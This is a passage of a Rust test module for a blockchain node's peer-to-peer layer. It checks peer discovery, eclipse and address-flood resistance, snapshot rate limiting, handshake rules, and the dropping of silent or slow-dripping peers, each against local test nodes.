    fn local_inability_is_not_the_peer_s_fault() {
        use crate::mempool::MempoolError as M;
        use crate::sig::{SchemeId, VerifyError};
        use crate::validate::ValidationError as V;
        let local = V::Signature(VerifyError::SchemeUnavailable(SchemeId::MlDsa87));
        let bad = V::Signature(VerifyError::InvalidSignature);
        assert_eq!(
            super::locally_unverifiable_scheme(&local),
            Some(SchemeId::MlDsa87)
        );
        assert_eq!(super::locally_unverifiable_scheme(&bad), None);
        let (local, bad) = (M::Validation(local), M::Validation(bad));
        assert!(!super::Node::tx_invalid_in_itself(&local));
        assert!(super::Node::tx_invalid_in_itself(&bad));
    }

    /// A policy spend that does not satisfy its policy is its author's doing
    /// and is penalized; a time lock not yet expired is not.
    #[test]
    fn policy_failures_are_penalized_except_early_ones() {
        use crate::mempool::MempoolError as M;
        use crate::policy::PolicyError as P;
        use crate::validate::ValidationError as V;
        for p in [
            P::WrongPreimage,
            P::DoesNotMatchLock,
            P::BadBranch { index: 3, arity: 2 },
            P::ExtraWitnessData(1),
            P::Malformed(crate::ser::ReadError::UnexpectedEnd),
            P::Unsigned,
        ] {
            assert!(
                super::Node::tx_invalid_in_itself(&M::Validation(V::Policy(p))),
                "{p:?}"
            );
        }
        let early = P::TooEarly {
            available_at: 10,
            height: 9,
        };
        assert!(!super::Node::tx_invalid_in_itself(&M::Validation(
            V::Policy(early)
        )));
    }

    /// ML-DSA is compiled by default: a bare `cargo build` gives a node that
    /// can verify mainnet. The dependency-free core remains available through
    /// `--no-default-features`, and it then refuses to start where it cannot
    /// verify.
    #[test]
    fn ml_dsa_is_compiled_by_default() {
        let manifest = include_str!("../Cargo.toml");
        assert!(
            manifest.contains("default = [\"mldsa\"]"),
            "the mldsa feature must be among the default features"
        );
    }
    use super::*;
    use crate::chain::genesis_block;
    use crate::consensus::TARGET_BLOCK_SECS;
    use crate::sig::SchemeId;

    const NETWORK: Network = Network::Regtest;
    const MAX_TRIES: u64 = 5_000_000;

    fn node() -> Node {
        let g = genesis_block(NETWORK);
        Node::new(NETWORK, Chain::new(NETWORK, g))
    }

    /// Two nodes starting from the same genesis.
    fn node_pair() -> (Node, Node) {
        let g = genesis_block(NETWORK);
        (
            Node::new(NETWORK, Chain::new(NETWORK, g.clone())),
            Node::new(NETWORK, Chain::new(NETWORK, g)),
        )
    }

    fn mine(n: &Node, count: usize) {
        for _ in 0..count {
            let b = n.with_chain(|c| {
                let t = c.tip().time + TARGET_BLOCK_SECS;
                c.mine_block(Hash256([2u8; 32]), SchemeId::LamportOts, &[], t, MAX_TRIES)
            });
            if let Some(b) = b {
                n.with_chain(|c| {
                    let t = b.header.time + 1;
                    c.connect(&b, t).expect("local connection")
                });
            }
        }
    }

    /// Waits for a condition to become true, without blocking indefinitely.
    fn wait_until(mut cond: impl FnMut() -> bool, seconds: u64) -> bool {
        let start = std::time::Instant::now();
        while start.elapsed() < Duration::from_secs(seconds) {
            if cond() {
                return true;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        cond()
    }

    /// Peer discovery, end to end: A knows addresses, B connects to A, and B
    /// learns them without anyone having given them to it.
    #[test]
    fn a_peer_learns_its_neighbor_s_addresses() {
        let (a, b) = node_pair();
        // A has heard of three peers, in three distinct ranges.
        let known = [
            crate::wire::NetAddr {
                ip: [93, 184, 216, 34],
                port: 21021,
                last_seen: 1_000,
            },
            crate::wire::NetAddr {
                ip: [8, 8, 8, 8],
                port: 21021,
                last_seen: 1_000,
            },
            crate::wire::NetAddr {
                ip: [1, 1, 1, 1],
                port: 21021,
                last_seen: 1_000,
            },
        ];
        assert_eq!(a.seed_addresses(&known), 3);
        assert_eq!(b.address_count(), 0);

        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");

        assert!(
            wait_until(|| b.address_count() >= 3, 10),
            "B did not learn A's addresses: {}",
            b.address_count()
        );

        // And it will never propose two addresses from the same group.
        let choice = b.addresses_to_try(10);
        let groups: std::collections::HashSet<[u8; 2]> =
            choice.iter().map(|x| crate::addr::group(x.ip)).collect();
        assert_eq!(groups.len(), choice.len());

        a.shutdown();
        b.shutdown();
    }

    /// A malicious peer that announces a thousand addresses from a single range
    /// must not be able to occupy its neighbor's address book.
    #[test]
    fn an_address_flood_does_not_fill_the_address_book() {
        let n = node();
        let mut flood = Vec::new();
        for i in 0..1_000u32 {
            flood.push(crate::wire::NetAddr {
                ip: [203, 0, (i >> 8) as u8, i as u8],
                port: 21021,
                last_seen: 1_000 + u64::from(i),
            });
        }
        n.seed_addresses(&flood);
        assert!(
            n.address_count() <= crate::addr::MAX_PER_GROUP,
            "{} addresses kept",
            n.address_count()
        );
        assert_eq!(n.addresses_to_try(50).len(), 1);
    }

    #[test]
    fn a_node_listens_and_accepts_a_connection() {
        let a = node();
        let b = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");

        assert!(
            wait_until(|| a.peer_count() == 1 && b.peer_count() == 1, 5),
            "the two nodes should have seen each other"
        );
        a.shutdown();
        b.shutdown();
    }

    /// An inbound connection does not count as outbound. This is the invariant
    /// that protects against eclipse: the maintenance loop aims for a number of
    /// **outbound** peers (chosen from the address book, with its group
    /// diversity); if an inbound connection counted toward them, an attacker
    /// would fill our slots from a single IP and we would never go looking for
    /// a diversified peer.
    #[test]
    fn an_inbound_connection_does_not_count_as_outbound() {
        let a = node();
        let b = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");

        assert!(
            wait_until(|| a.peer_count() == 1 && b.peer_count() == 1, 5),
            "the two nodes should have seen each other"
        );

        // b initiated: it is an outbound one for b. a accepted it: an inbound
        // one for a, which must therefore count no outbound peer.
        assert_eq!(b.peer_count_outbound(), 1, "b initiated the connection");
        assert_eq!(
            a.peer_count_outbound(),
            0,
            "a only accepted: no outbound one, otherwise the eclipse gets through"
        );
        a.shutdown();
        b.shutdown();
    }

    /// The bucket bounds what a peer extracts from the snapshot service.
    ///
    /// Time is supplied by the test, never read from a clock: a rate rule that
    /// can only be tested by sleeping is a poorly tested rule.
    #[test]
    fn the_snapshot_bucket_bounds_the_rate() {
        let t0 = Instant::now();
        let mut bucket = TokenBucket::new(t0);

        // The initial reserve is served in one go, and not one byte more.
        assert!(
            bucket.allow(SNAPSHOT_BUCKET_MAX, t0),
            "the initial reserve must be served"
        );
        assert!(
            !bucket.allow(1, t0),
            "beyond the reserve, nothing more is served without waiting"
        );

        // One elapsed second credits exactly the granted rate.
        let t1 = t0 + Duration::from_secs(1);
        assert!(
            bucket.allow(SNAPSHOT_RATE_PER_SEC, t1),
            "one second must credit one second's worth of rate"
        );
        assert!(!bucket.allow(1, t1), "and nothing more");

        // The bucket does not overflow: a long absence does not give unlimited
        // credit, otherwise waiting would be enough to take everything back in
        // one go.
        let t2 = t1 + Duration::from_secs(3600);
        assert!(
            bucket.allow(SNAPSHOT_BUCKET_MAX, t2),
            "the capacity is owed"
        );
        assert!(
            !bucket.allow(1, t2),
            "but never more than the capacity, however long the wait"
        );
    }

    /// An honest newcomer must not be hindered: downloading an entire snapshot
    /// is an operation it only does once.
    #[test]
    fn the_bucket_lets_an_honest_download_through() {
        let t0 = Instant::now();
        let mut bucket = TokenBucket::new(t0);
        let chunk = crate::fast_sync::CHUNK_SIZE as u64;

        // A 64 MiB snapshot, requested chunk by chunk at the pace the network
        // delivers them: everything gets through.
        let mut served = 0u32;
        let mut t = t0;
        for _ in 0..64 {
            if bucket.allow(chunk, t) {
                served += 1;
            }
            // Half a second between two chunks: the real rate of an ordinary
            // link, well below the granted limit.
            t += Duration::from_millis(500);
        }
        assert_eq!(served, 64, "an honest download must lose nothing");
    }

    /// Abuse, on the other hand, is brought down to the granted rate: the tight
    /// loop no longer yields anything.
    #[test]
    fn the_bucket_throttles_a_tight_loop() {
        let t0 = Instant::now();
        let mut bucket = TokenBucket::new(t0);
        let chunk = crate::fast_sync::CHUNK_SIZE as u64;

        // A thousand requests at the same instant, as an attacker would do.
        let mut served = 0u32;
        for _ in 0..1_000 {
            if bucket.allow(chunk, t0) {
                served += 1;
            }
        }
        let cap = (SNAPSHOT_BUCKET_MAX / chunk) as u32;
        assert_eq!(
            served, cap,
            "a tight loop must only obtain the reserve, that is {cap} chunks"
        );
        assert!(
            served < 1_000,
            "without the bucket, all thousand requests would have been served"
        );
    }

    /// A lone `VerAck`, without a prior `Version`, must not complete the
    /// handshake: otherwise a peer would skip the negotiation and the nonce
    /// check, and open access to expensive messages with a single frame.
    #[test]
    fn a_lone_verack_does_not_complete_the_handshake() {
        use std::io::Write;
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        let magic = magic_for(NETWORK);

        let mut s = std::net::TcpStream::connect(addr).expect("connection");
        s.write_all(&Message::VerAck.frame(magic)).unwrap();
        s.flush().unwrap();

        assert!(
            wait_until(|| a.peer_count() == 1, 5),
            "the TCP connection must be accepted"
        );
        // But never marked handshaked on an orphan verack.
        assert!(
            !wait_until(
                || {
                    let g = a.shared.lock().unwrap();
                    g.peers.values().any(|p| p.handshaked)
                },
                2
            ),
            "a verack without version must not complete the handshake"
        );
        a.shutdown();
    }

    /// A peer from an earlier version of the protocol is disconnected at the
    /// handshake: it does not validate the same rules, and exchanging with it
    /// would only produce mutual rejections.
    #[test]
    fn a_peer_from_an_earlier_version_is_dropped_at_the_handshake() {
        use std::io::Write;
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        let magic = magic_for(NETWORK);

        let mut s = std::net::TcpStream::connect(addr).expect("connection");
        let old = Message::Version {
            version: MIN_PROTOCOL_VERSION - 1,
            timestamp: unix_now(),
            nonce: 0x1234_5678,
            user_agent: "q21:0.1".into(),
            start_height: 0,
        };
        s.write_all(&old.frame(magic)).unwrap();
        s.flush().unwrap();

        // The peer is accepted at the TCP level then dropped: it does not stay.
        assert!(
            wait_until(|| a.peer_count() == 0, 5) && {
                std::thread::sleep(std::time::Duration::from_millis(300));
                a.peer_count() == 0
            },
            "a peer from an earlier version must be dropped"
        );
        assert!(
            !{
                let g = a.shared.lock().unwrap();
                g.peers.values().any(|p| p.handshaked)
            },
            "and never marked handshaked"
        );
        a.shutdown();
    }

    /// The user agent names the release that runs, and a peer of an older
    /// release that announced `q21:0.4` is still recognised by its token.
    #[test]
    fn the_user_agent_names_the_running_release() {
        let base = user_agent_base();
        assert_eq!(base, format!("q21:{}", env!("CARGO_PKG_VERSION")));
        assert!(!base.contains('+'));
        let ua = format!("{base}{}", crate::wire::CHANNELS_CAPABILITY);
        assert!(crate::wire::user_agent_advertises_channels(&ua));
        let v = crate::wire::POLICY_ACTIVATION_VERSION;
        assert!(channel_capable(Network::Testnet, v, &ua));
        let older = format!("q21:0.4{}", crate::wire::CHANNELS_CAPABILITY);
        assert!(channel_capable(Network::Testnet, v, &older));
    }

    /// The word of sealed channels is said by a node whose channels offer them,
    /// where their rule has a height, and by no other: a peer that reads it
    /// sends what an older one takes for a fault. It is read whole.
    #[test]
    fn sealed_channels_are_announced_only_by_who_offers_them() {
        struct Offers(bool);
        impl ChannelSink for Offers {
            fn deliver(&self, _: u64, _: &ChannelLink, _: &[u8]) -> ChannelOutcome {
                ChannelOutcome::default()
            }
            fn offers_seals(&self) -> bool {
                self.0
            }
        }
        use crate::wire::user_agent_advertises_seals as announced;
        let (a, b) = node_pair();
        let says = |n: &Node, net| announced(&n.user_agent(net, true));
        assert!(!says(&a, Network::Regtest), "no channels at all");
        a.set_channel_sink(Arc::new(Offers(true)));
        b.set_channel_sink(Arc::new(Offers(false)));
        assert!(says(&a, Network::Regtest));
        assert!(says(&a, Network::Testnet), "from the first link");
        assert!(!says(&b, Network::Regtest));
        assert!(!says(&a, Network::Mainnet));
        let whole = a.user_agent(Network::Regtest, true);
        assert!(whole.ends_with("+chanv3+splice1+seal1"), "{whole}");
        assert!(whole.len() <= crate::wire::MAX_USER_AGENT);
        assert_eq!(shown_agent(&whole), format!("\"{whole}\""));
        assert!(!announced(&a.user_agent(Network::Regtest, false)));
        assert!(!announced(&format!("{whole}0")), "another word");
        assert!(announced(&format!("{whole}+more")));
        // The word alone, without channels, is nothing.
        assert!(!announced("q21:0.6.12+seal1"));
    }

    /// A channel peer advertises the channel protocol 3 and, on testnet,
    /// follows the policy activation: a user agent alone does not make one.
    #[test]
    fn a_channel_peer_also_follows_the_activation() {
        let ua = format!("q21:0.4{}", crate::wire::CHANNELS_CAPABILITY);
        let v = crate::wire::POLICY_ACTIVATION_VERSION;
        assert!(channel_capable(Network::Testnet, v, &ua));
        assert!(!channel_capable(Network::Testnet, 4, &ua));
        assert!(!channel_capable(Network::Testnet, v, "q21:0.4+chan"));
        // Regtest has no transition: the capability is enough, as in 0.4.10.
        assert!(channel_capable(Network::Regtest, 4, &ua));
    }

    /// Regtest opens policies at its first block and mainnet never does:
    /// neither has a transition, so every peer is offered everything, as in
    /// 0.4.10.
    #[test]
    fn without_a_transition_every_version_follows() {
        for network in [Network::Regtest, Network::Mainnet] {
            assert!(!crate::policy::has_transition(network));
            for version in [MIN_PROTOCOL_VERSION, 4, PROTOCOL_VERSION] {
                assert!(follows_activation(network, version));
            }
        }
    }

    /// A 0.4.10 node speaks protocol 4: it predates the policy activation but
    /// is still a peer, as it must be until the activation height.
    #[test]
    fn a_0_4_10_peer_completes_the_handshake() {
        use std::io::Write;
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        let magic = magic_for(NETWORK);
        let mut s = std::net::TcpStream::connect(addr).expect("connection");
        let v4 = Message::Version {
            version: 4,
            timestamp: unix_now(),
            nonce: 0x0410,
            user_agent: "q21:0.4".into(),
            start_height: 0,
        };
        s.write_all(&v4.frame(magic)).unwrap();
        s.write_all(&Message::VerAck.frame(magic)).unwrap();
        s.flush().unwrap();
        assert!(
            wait_until(
                || {
                    let g = a.shared.lock().unwrap();
                    g.peers.values().any(|p| p.handshaked && p.version == 4)
                },
                5
            ),
            "a version-4 peer must stay welcome"
        );
        a.shutdown();
    }

    #[test]
    fn the_handshake_announces_the_height() {
        let (a, b) = node_pair();
        mine(&a, 3);
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");

        assert!(
            wait_until(
                || {
                    let g = b.shared.lock().unwrap();
                    g.peers
                        .values()
                        .any(|p| p.handshaked && p.start_height == 3)
                },
                5
            ),
            "b should have learned that a is at height 3"
        );
        a.shutdown();
        b.shutdown();
    }

    /// A silent peer ends up disconnected, and its slot freed.
    ///
    /// # The defect locked down here
    ///
    /// The read loop set a 120-second timeout on the socket and handled its
    /// expiry with `continue`: it started waiting again, indefinitely. A peer
    /// that stops sending was therefore never removed.
    ///
    /// Consequence, observed on a real laptop: you close the MacBook's lid, the
    /// connection dies without any FIN or RST arriving, and the node keeps a
    /// ghost peer. The peer count stays at one, the maintenance loop — which
    /// only searches if peers are missing — has nothing to do, and the chain
    /// stops at the height it was at. It stayed there.
    ///
    /// On a public network, it is also an eclipse path: opening connections
    /// and then going quiet is enough to occupy every slot.
    ///
    /// The test cannot wait a hundred seconds: it ages the last reception by
    /// hand, which is exactly what time would have done.
    #[test]
    fn a_silent_peer_is_dropped_and_its_slot_freed() {
        let (a, b) = node_pair();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");
        assert!(wait_until(|| b.peer_count() == 1, 20), "no peer");

        // Nothing must move as long as the peer talks.
        assert_eq!(b.maintain_peers(), 0, "a live peer was dropped");
        assert_eq!(b.peer_count(), 1);

        // Time passes, and nothing arrives anymore.
        {
            let mut g = b.shared.lock().unwrap();
            let old = Instant::now()
                .checked_sub(MAX_SILENCE + Duration::from_secs(5))
                .expect("clock");
            for p in g.peers.values_mut() {
                p.last_received = old;
            }
        }
        assert_eq!(b.maintain_peers(), 1, "the silent peer was not dropped");
        assert_eq!(
            b.peer_count(),
            0,
            "the silent peer's slot was not freed: the node will always \
             believe it has a peer, and will look for no one"
        );

        // And the freed slot can be taken again: that is the whole point of the
        // operation.
        b.connect(addr).expect("reconnection");
        assert!(wait_until(|| b.peer_count() == 1, 20), "no reconnection");

        a.shutdown();
        b.shutdown();
    }

    /// After a possible sleep, live links are kept and dead ones dropped:
    /// the check is a ping, not a cut.
    #[test]
    fn a_sleep_check_keeps_live_links_and_drops_dead_ones() {
        let (a, b) = node_pair();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");
        assert!(
            wait_until(|| b.peer_count_established() == 1, 20),
            "no peer"
        );
        // A second link whose other end never answers: a machine gone.
        let dead = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let s = TcpStream::connect(dead.local_addr().unwrap()).unwrap();
        let dead_id = b.start_peer(s, true);
        assert!(wait_until(|| b.peer_count() == 2, 5));
        // As if its handshake had completed before the machine went away:
        // the check is for established links.
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&dead_id)
            .unwrap()
            .handshaked = true;

        assert_eq!(b.probe_all_peers(), 2);
        // Within the grace, nobody is dropped yet.
        assert_eq!(b.maintain_peers(), 0);
        // The live peer answers the ping.
        assert!(wait_until(
            || {
                let g = b.shared.lock().unwrap();
                g.peers
                    .values()
                    .filter(|p| p.pending_ping.is_none())
                    .count()
                    == 1
            },
            10
        ));
        // Past the grace: as if PROBE_GRACE had elapsed for the silent one.
        {
            let mut g = b.shared.lock().unwrap();
            for p in g.peers.values_mut() {
                if p.pending_ping.is_some() {
                    p.last_received = p
                        .last_received
                        .checked_sub(PROBE_GRACE + Duration::from_secs(1))
                        .unwrap();
                }
            }
        }
        assert_eq!(b.maintain_peers(), 1, "the dead link is dropped");
        assert_eq!(b.peer_count_established(), 1, "the live link is kept");
        a.shutdown();
        b.shutdown();
    }

    /// A shorter silence triggers a `Ping`, without disconnecting.
    ///
    /// Disconnecting at the first silence would be as wrong as never
    /// disconnecting: a slow link, a busy peer, and we end up reopening
    /// connections nonstop. We first ask the peer to show signs of life.
    #[test]
    fn a_brief_silence_queries_the_peer_without_dropping_it() {
        let (a, b) = node_pair();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");
        assert!(wait_until(|| b.peer_count() == 1, 20), "no peer");

        {
            let mut g = b.shared.lock().unwrap();
            let old = Instant::now()
                .checked_sub(PING_AFTER + Duration::from_secs(2))
                .expect("clock");
            for p in g.peers.values_mut() {
                p.last_received = old;
            }
        }
        assert_eq!(
            b.maintain_peers(),
            0,
            "a peer that was merely silent was dropped"
        );
        assert_eq!(b.peer_count(), 1);

        // The peer answers: the reply brings it back to life, and the next
        // maintenance finds nothing more to drop.
        assert!(
            wait_until(
                || {
                    let g = b.shared.lock().unwrap();
                    g.peers
                        .values()
                        .all(|p| p.last_received.elapsed() < PING_AFTER)
                },
                20
            ),
            "the peer did not answer the Ping"
        );

        a.shutdown();
        b.shutdown();
    }

    /// A raw connection to `a` that has introduced itself; returns it with
    /// the id `a` gave it.
    fn introduced_peer(a: &Node, addr: SocketAddr) -> (TcpStream, u64) {
        use std::io::Write;
        let magic = magic_for(NETWORK);
        let mut s = TcpStream::connect(addr).expect("connection");
        let v = Message::Version {
            version: PROTOCOL_VERSION,
            timestamp: unix_now(),
            nonce: 0x5106,
            user_agent: "q21:test".into(),
            start_height: 0,
        };
        s.write_all(&v.frame(magic)).unwrap();
        s.write_all(&Message::VerAck.frame(magic)).unwrap();
        assert!(
            wait_until(|| a.peer_count_established() == 1, 10),
            "handshake"
        );
        let id = *a.shared.lock().unwrap().peers.keys().next().unwrap();
        (s, id)
    }

    /// The reception state of peer `id`.
    fn rx_of(a: &Node, id: u64) -> Arc<Rx> {
        a.shared.lock().unwrap().peers[&id].rx.clone()
    }

    /// Ages the last whole frame received from every peer past `MAX_SILENCE`.
    fn age_last_frames(a: &Node) {
        let old = Instant::now()
            .checked_sub(MAX_SILENCE + Duration::from_secs(5))
            .expect("clock");
        for p in a.shared.lock().unwrap().peers.values_mut() {
            p.last_received = old;
        }
    }

    /// A block arriving slowly keeps its peer: silence is judged on bytes,
    /// not on whole frames. Up to 0.6.4 a block of 1.86 MiB arriving over a
    /// slow link for more than `MAX_SILENCE` made its honest sender "silent"
    /// in the middle of the transfer.
    #[test]
    fn a_block_arriving_slowly_keeps_its_peer() {
        use std::io::Write;
        let (a, other) = node_pair();
        mine(&other, 1);
        let block = other.with_chain(|c| c.block_at(1).unwrap());
        let addr = a.listen("127.0.0.1:0").expect("listen");
        let (mut s, id) = introduced_peer(&a, addr);
        let rx = rx_of(&a, id);
        let frame = Message::Block(Box::new(block.clone())).frame(magic_for(NETWORK));
        let (first, rest) = frame.split_at(frame.len() - 10);
        s.write_all(first).unwrap();
        assert!(
            wait_until(|| rx.partial_at().is_some(), 5),
            "part of the frame read"
        );
        // The read loop stamps the partial frame first and names its body
        // just after, or at a later read when the first bytes were too few:
        // a busy machine (a Windows runner) looked in between.
        assert!(wait_until(|| rx.body().is_some(), 5), "no body named");
        assert_eq!(
            rx.body().map(|b| b.0),
            Some(block.header.block_id()),
            "the body named"
        );
        // No whole frame for longer than the silence limit, bytes a moment ago.
        age_last_frames(&a);
        assert_eq!(a.maintain_peers(), 0, "a peer sending a block was dropped");
        // The rest arrives: the block is taken, the peer kept.
        s.write_all(rest).unwrap();
        assert!(wait_until(|| a.height() == 1, 10), "the block arrived");
        assert!(wait_until(|| rx.partial_at().is_none(), 5));
        assert_eq!(rx.body().map(|b| b.0), None);
        assert_eq!(a.peer_count(), 1);
        a.shutdown();
    }

    /// A peer whose frame we are still handling — waiting for the lock, a
    /// budget, or room in its queue — is not silent: we are the one not
    /// reading. Once handled, its silence counts again.
    #[test]
    fn a_peer_is_not_silent_while_its_reply_waits_for_room() {
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        let (_s, id) = introduced_peer(&a, addr);
        let rx = rx_of(&a, id);
        rx.set_busy(true);
        age_last_frames(&a);
        assert_eq!(a.maintain_peers(), 0, "dropped while we were not reading");
        rx.set_busy(false);
        age_last_frames(&a);
        assert_eq!(a.maintain_peers(), 1, "a silent peer is still dropped");
        a.shutdown();
    }

    /// The exemption of a frame still in our hands has a bound: a peer that
    /// keeps its own reply waiting for room for ever — filling its queue,
    /// then taking one chunk before each write timeout — is judged again
    /// past three silence limits, silent and withholding.
    #[test]
    fn a_reply_stuck_for_ever_does_not_keep_its_peer() {
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        let (_s, id) = introduced_peer(&a, addr);
        let rx = rx_of(&a, id);
        // Stamps count from `clock_origin`, an hour before the first stamp
        // at most: on a machine up for less than that (a fresh test runner),
        // five minutes ago cannot be stamped, and the test has nothing to
        // check.
        let Some(oldest) = Instant::now().checked_sub(busy_grace() + Duration::from_secs(5)) else {
            return;
        };
        if oldest < clock_origin() {
            return;
        }
        let since = |ago: Duration| {
            let at = Instant::now().checked_sub(ago).expect("clock");
            rx.busy_since.store(stamp(at), Ordering::Relaxed);
        };
        since(busy_grace() - Duration::from_secs(5));
        age_last_frames(&a);
        assert_eq!(a.maintain_peers(), 0, "within the bound");
        since(busy_grace() + Duration::from_secs(5));
        age_last_frames(&a);
        assert_eq!(
            a.maintain_peers(),
            1,
            "a reply stuck for ever keeps its peer"
        );
        a.shutdown();
    }

    /// A frame dripped below `MIN_FRAME_RATE` is dropped once it has been
    /// arriving for longer than the silence limit; a slow frame above it is
    /// not. The read loop's clock is moved forward instead of waiting.
    #[test]
    fn a_frame_dripped_below_the_floor_is_dropped() {
        use std::io::Write;
        let a = node();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        // A frame header announcing a block of one mebibyte.
        let mut header = magic_for(NETWORK).to_vec();
        header.extend_from_slice(b"block\0\0\0\0\0\0\0");
        header.extend_from_slice(&(1024u32 * 1024).to_le_bytes());
        header.extend_from_slice(&[0u8; 4]);
        let age = MAX_SILENCE + Duration::from_secs(10);

        // One byte at a time.
        let mut s = TcpStream::connect(addr).expect("connection");
        s.write_all(&header).unwrap();
        s.write_all(&[0]).unwrap();
        assert!(wait_until(|| a.peer_count() == 1, 5));
        let id = *a.shared.lock().unwrap().peers.keys().next().unwrap();
        let rx = rx_of(&a, id);
        assert!(wait_until(|| rx.partial_at().is_some(), 5));
        rx.skew_ms.store(age.as_millis() as u64, Ordering::Relaxed);
        s.write_all(&[0]).unwrap();
        assert!(
            wait_until(|| a.peer_count() == 0, 5),
            "a dripping frame keeps its slot"
        );

        // About four kibibytes a second of its age.
        let mut s = TcpStream::connect(addr).expect("connection");
        s.write_all(&header).unwrap();
        let part = 4096 * age.as_secs() as usize;
        s.write_all(&vec![0u8; part]).unwrap();
        assert!(wait_until(|| a.peer_count() == 1, 5));
        let id = *a.shared.lock().unwrap().peers.keys().next().unwrap();
        let rx = rx_of(&a, id);
        assert!(wait_until(|| rx.partial_at().is_some(), 5));
        // Every byte sent so far read.
        std::thread::sleep(Duration::from_millis(500));
        rx.skew_ms.store(age.as_millis() as u64, Ordering::Relaxed);
        s.write_all(&[0]).unwrap();
        std::thread::sleep(Duration::from_millis(500));
        assert_eq!(
            a.peer_count(),
            1,
            "a slow frame above the floor was dropped"
        );
        a.shutdown();
    }

    /// A disconnect is said with who, which way, why, and the numbers.
    #[test]
    fn a_drop_is_reported_with_its_reason() {
        let a: SocketAddr = "203.0.113.7:21121".parse().unwrap();
        assert_eq!(
            drop_line(
                a,
                true,
                6,
                DropReason::Silent,
                "for 104 s (last frame 104 s ago, ping unanswered for 59 s, 3.9 MiB queued)"
            ),
            "  peer 203.0.113.7:21121 (outbound, protocol 6) disconnected: silent for 104 s \
             (last frame 104 s ago, ping unanswered for 59 s, 3.9 MiB queued)"
        );
        assert_eq!(
            drop_line(
                a,
                false,
                0,
                DropReason::Handshake,
                "after 30 s (its version was not received)"
            ),
            "  peer 203.0.113.7:21121 (inbound, protocol not yet known) disconnected: \
             handshake not finished after 30 s (its version was not received)"
        );
        assert!(
            drop_line(a, true, 6, DropReason::Withholding, "(score 100)")
                .ends_with("disconnected: withholding (score 100)")
        );
        assert!(
            drop_line(a, true, 6, DropReason::Misconduct, "(score 100; last: x)")
                .ends_with("disconnected: misconduct (score 100; last: x)")
        );
        assert!(drop_line(
            a,
            true,
            6,
            DropReason::SlowFrame,
            "(1.2 of 1.9 MiB in 612 s)"
        )
        .ends_with("disconnected: frame too slow (1.2 of 1.9 MiB in 612 s)"));
        assert_eq!(mib(4_089_446), "3.9");

        // A silent peer dropped by the maintenance is counted under its
        // reason.
        let n = node();
        let addr = n.listen("127.0.0.1:0").expect("listen");
        let (_s, _id) = introduced_peer(&n, addr);
        age_last_frames(&n);
        assert_eq!(n.maintain_peers(), 1);
        assert_eq!(n.stats.drops_silent.load(Ordering::Relaxed), 1);
        assert_eq!(n.stats.drops_misconduct.load(Ordering::Relaxed), 0);
        n.shutdown();
    }

    /// A disconnect report decided under the node's lock waits there, and is
    /// written once the peer is disconnected, with the lock let go: a write
    /// to a blocked standard error must not hold the node.
    #[test]
    fn a_drop_report_is_written_once_the_lock_is_let_go() {
        let n = node();
        let addr: SocketAddr = "203.0.113.7:21121".parse().unwrap();
        fake_peer(&n, 1, addr, true);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&1).unwrap();
            p.ban_score = BAN_THRESHOLD;
            report_banned(&n.stats, p, "invalid block");
        }
        let pending = n.stats.drop_log.lock().unwrap().pending.clone();
        assert_eq!(pending.len(), 1, "written under the lock");
        assert!(pending[0].contains("203.0.113.7:21121"));
        assert!(pending[0].ends_with("misconduct (score 100; last: invalid block)"));
        n.disconnect(1);
        assert!(n.stats.drop_log.lock().unwrap().pending.is_empty());
    }

    /// At most `DROP_REPORTS_PER_MINUTE` lines a minute; the next one says
    /// how many were not written.
    #[test]
    fn reports_are_limited_per_minute() {
        let mut r = [DropReports::default(), DropReports::default()];
        let t = Instant::now();
        let s = Duration::from_secs;
        let written = (0..25)
            .filter(|_| admit_report(&mut r, true, t).is_some())
            .count();
        assert_eq!(written, DROP_REPORTS_PER_MINUTE as usize);
        assert_eq!(admit_report(&mut r, true, t + s(59)), None);
        assert_eq!(admit_report(&mut r, true, t + s(60)), Some(16), "the count");
        assert_eq!(admit_report(&mut r, true, t + s(61)), Some(0));
    }

    /// A clock that goes back does not silence the reports: the minute is
    /// counted on the monotonic clock, and a time before its start opens a
    /// new one.
    #[test]
    fn a_clock_going_back_does_not_silence_the_reports() {
        let mut r = [DropReports::default(), DropReports::default()];
        let later = Instant::now() + Duration::from_secs(7200);
        for _ in 0..DROP_REPORTS_PER_MINUTE {
            assert!(admit_report(&mut r, true, later).is_some());
        }
        assert_eq!(admit_report(&mut r, true, later), None);
        let earlier = later - Duration::from_secs(3600);
        assert_eq!(admit_report(&mut r, true, earlier), Some(1), "silenced");
    }

    /// A flood of inbound disconnects does not hide the loss of an outbound
    /// peer.
    #[test]
    fn an_inbound_flood_does_not_hide_an_outbound_drop() {
        let mut r = [DropReports::default(), DropReports::default()];
        let t = Instant::now();
        for _ in 0..1000 {
            admit_report(&mut r, false, t);
        }
        assert_eq!(admit_report(&mut r, false, t), None);
        assert_eq!(admit_report(&mut r, true, t), Some(0));
    }

    /// The test that proves phase 4 works.
    #[test]
    fn two_nodes_synchronize_over_tcp() {
        let (a, b) = node_pair();
        mine(&a, 12);
        assert_eq!(a.height(), 12);
        assert_eq!(b.height(), 0);

        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");

        assert!(
            wait_until(|| b.height() == 12, 30),
            "b stayed at height {}",
            b.height()
        );
        assert_eq!(b.tip_id(), a.tip_id(), "the tips must match");
        assert_eq!(
            b.with_chain(|c| c.utxo.total_value()),
            a.with_chain(|c| c.utxo.total_value()),
            "the UTXO sets must match"
        );
        // Proof that the bytes really went over the wire: without it, a test
